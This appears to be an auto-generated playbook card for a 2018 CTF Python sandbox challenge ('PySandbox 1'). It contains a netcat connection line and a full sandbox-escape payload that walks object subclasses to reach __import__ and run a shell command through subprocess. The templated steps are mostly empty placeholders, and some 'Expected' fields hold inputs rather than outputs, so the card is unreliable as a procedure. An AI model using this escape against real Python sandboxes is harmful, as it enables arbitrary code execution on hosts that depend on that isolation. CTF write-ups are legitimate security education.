# PySandbox 1 (misc, 121p, 52 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6409B71C6630A82F`
> Repository: p4-team/ctf
> Original path: 2018-09-01-tokyowesterns/misc_pysandbox/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-01-tokyowesterns/misc_pysandbox/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018 09 01 Tokyowesterns
**Difficulty:** 

## Description

Public 2018 09 01 tokyowesterns write-up for PySandbox 1 (misc, 121p, 52 solved).

## Concept

Public 2018 09 01 tokyowesterns write-up for PySandbox 1 (misc, 121p, 52 solved).

## Objective

Reproduce the documented solution for PySandbox 1 (misc, 121p, 52 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nc pwn1.chal.ctf.westerns.tokyo 30001
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** | ListComp(expr elt, comprehension* generators)
 | SetComp(expr elt, comprehension* generators)
 | DictComp(expr key, expr value, comprehension* generators)

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** 'ListComp': ['elt'],
'SetComp': ['elt'],
'DictComp': ['key', 'value'],

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** []

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** [1 for x in [eval("sys.stdout.write(repr([t for t in ().__class__.__base__.__subclasses__() if t.__name__ == 'Sized'][0].__len__.__globals__['__builtins__']['__import__']('subprocess').check_output('cat flag', shell=True)))")]]

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** | Subscript(expr value, slice slice, expr_context ctx)

## Source

- Repository: `p4-team/ctf`
- Path: `2018-09-01-tokyowesterns/misc_pysandbox/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-01-tokyowesterns/misc_pysandbox/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
